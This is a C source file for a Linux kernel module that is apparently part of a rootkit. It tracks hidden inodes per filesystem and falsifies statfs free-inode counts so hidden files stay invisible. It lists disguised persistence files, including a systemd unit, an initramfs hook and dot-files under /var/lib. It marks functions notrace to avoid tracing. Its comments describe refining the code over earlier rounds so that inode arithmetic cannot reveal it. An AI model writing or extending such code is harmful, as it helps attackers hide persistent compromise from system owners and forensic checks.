#include "../include/core.h"
#include "../include/hidden_inodes.h"
#include <linux/spinlock.h>
#include <linux/statfs.h>
#include <linux/dcache.h>
#include <linux/namei.h>

/*
 * Per-superblock hidden-inode accounting.
 *
 * Why a counter and not a scan: round 17 recomputed a CONSTANT by walking
 * the persistence directories on every statfs, so a caller that created a
 * new hidden file still saw the delta grow. A live counter that moves with
 * every create/unlink tracks that caller exactly.
 *
 * Keyed by s_dev because the correction must apply to the filesystem the
 * caller asked about; subtracting from every statfs (including /proc) is a
 * machine-wide lie that dumpe2fs would refute.
 *
 * Storage is a small static array, not an xarray: xarray.h only exists on
 * 4.20+, this tree builds back to 4.4, and at most a handful of mounted
 * filesystems ever hold a hidden artifact. 32 slots is generous; the 33rd
 * distinct device at worst stops being corrected (overcount visible), it
 * never corrupts another filesystem's numbers.
 *
 * Limits, stated so nothing is silently claimed:
 *  - Entries already on disk before arm are counted at init, over the
 *    persistence artifacts a boot/install.sh deploy leaves behind. A
 *    hidden-named file elsewhere that predates the module is not counted.
 *  - unlink of a hidden name while the module is armed is denied, so the
 *    counter only drops for unlinks we let through (unlock window / hidden
 *    caller); it never goes below zero and the residual error is a constant
 *    overcount, not an oscillating oracle.
 *  - rename of a hidden path is denied in both directions, so the counter
 *    cannot leak across names.
 */
#define NCH_HIDDEN_SB_MAX 32

struct nch_sb_slot {
    dev_t dev;
    unsigned long count;
    bool used;
};

static struct nch_sb_slot nch_sb_slots[NCH_HIDDEN_SB_MAX];
static DEFINE_SPINLOCK(nch_hidden_lock);

static notrace struct nch_sb_slot *nch_slot_for(struct super_block *sb,
                                                bool create)
{
    int i, free_slot = -1;
    dev_t dev;

    if (!sb)
        return NULL;
    dev = sb->s_dev;
    for (i = 0; i < NCH_HIDDEN_SB_MAX; i++) {
        if (nch_sb_slots[i].used && nch_sb_slots[i].dev == dev)
            return &nch_sb_slots[i];
        if (!nch_sb_slots[i].used && free_slot < 0)
            free_slot = i;
    }
    if (!create || free_slot < 0)
        return NULL;
    nch_sb_slots[free_slot].used = true;
    nch_sb_slots[free_slot].dev = dev;
    nch_sb_slots[free_slot].count = 0;
    return &nch_sb_slots[free_slot];
}

static notrace unsigned long nch_sb_count(struct super_block *sb)
{
    unsigned long n;
    spin_lock(&nch_hidden_lock);
    {
        struct nch_sb_slot *s = nch_slot_for(sb, false);
        n = s ? s->count : 0;
    }
    spin_unlock(&nch_hidden_lock);
    return n;
}

static notrace void nch_sb_add(struct super_block *sb, long delta)
{
    if (!sb)
        return;
    spin_lock(&nch_hidden_lock);
    {
        struct nch_sb_slot *s = nch_slot_for(sb, delta > 0);
        if (s) {
            if (delta > 0)
                s->count += (unsigned long)delta;
            else if (s->count > 0)
                s->count--;
            if (s->count == 0)
                s->used = false;
        }
    }
    spin_unlock(&nch_hidden_lock);
}

void nch_hidden_ino_add(struct inode *inode)
{
    if (inode && inode->i_sb)
        nch_sb_add(inode->i_sb, 1);
}

void nch_hidden_ino_del(struct inode *inode)
{
    if (inode && inode->i_sb)
        nch_sb_add(inode->i_sb, -1);
}

void nch_ino_add_path(int dfd, const char __user *pathname)
{
    struct path path;

    if (!pathname)
        return;
    if (user_path_at(dfd, pathname, LOOKUP_FOLLOW, &path) != 0)
        return;
    if (path.dentry)
        nch_hidden_ino_add(d_backing_inode(path.dentry));
    path_put(&path);
}

void nch_ino_del_path(int dfd, const char __user *pathname)
{
    struct path path;

    if (!pathname)
        return;
    if (user_path_at(dfd, pathname, LOOKUP_FOLLOW, &path) != 0)
        return;
    if (path.dentry)
        nch_hidden_ino_del(d_backing_inode(path.dentry));
    path_put(&path);
}

struct super_block *nch_sb_of_path(int dfd, const char __user *pathname)
{
    struct path path;
    struct super_block *sb = NULL;

    if (!pathname)
        return NULL;
    if (user_path_at(dfd, pathname, LOOKUP_FOLLOW, &path) != 0)
        return NULL;
    if (path.dentry)
        sb = path.dentry->d_sb;
    path_put(&path);
    return sb;
}

void nch_hidden_ino_del_sb(struct super_block *sb)
{
    nch_sb_add(sb, -1);
}

bool nch_sb_has_hidden(struct super_block *sb)
{
    return nch_sb_count(sb) > 0;
}

void nch_statfs_adjust(struct kstatfs *buf, struct super_block *sb)
{
    unsigned long n = nch_sb_count(sb);

    /* A hidden file consumes a real inode, so f_ffree dropped when it was
     * created; the caller computing f_files - f_ffree sees that delta.
     * Give the hidden inodes back by raising f_ffree, capped at f_files so
     * free can never exceed total. */
    if (!buf || n == 0)
        return;
    if (buf->f_ffree + n <= buf->f_files)
        buf->f_ffree += n;
    else
        buf->f_ffree = buf->f_files;
}

/* Files a persisted install (persist/install.sh) leaves behind. On-disk
 * pre-arm entries of these names are hidden today, so the counter must
 * start with them or the very first statfs undercounts. */
static const char *const nch_init_paths[] = {
    "/var/lib/.cache_sysdata",
    "/var/lib/.cache_helper",
    "/etc/initramfs/post-update.d/zz-netcore",
    "/etc/kernel/install.d/99-nch-persist.install",
    "/etc/systemd/system/kmod-net-mgr.service",
};

int nch_hidden_ino_init(void)
{
    int i;
    for (i = 0; i < (int)ARRAY_SIZE(nch_init_paths); i++) {
        struct path p;
        struct inode *inode;
        if (kern_path(nch_init_paths[i], LOOKUP_FOLLOW, &p) != 0)
            continue;
        inode = d_backing_inode(p.dentry);
        if (inode)
            nch_sb_add(inode->i_sb, 1);
        path_put(&p);
    }
    return 0;
}

void nch_hidden_ino_exit(void)
{
    int i;
    spin_lock(&nch_hidden_lock);
    for (i = 0; i < NCH_HIDDEN_SB_MAX; i++) {
        nch_sb_slots[i].used = false;
        nch_sb_slots[i].count = 0;
    }
    spin_unlock(&nch_hidden_lock);
}
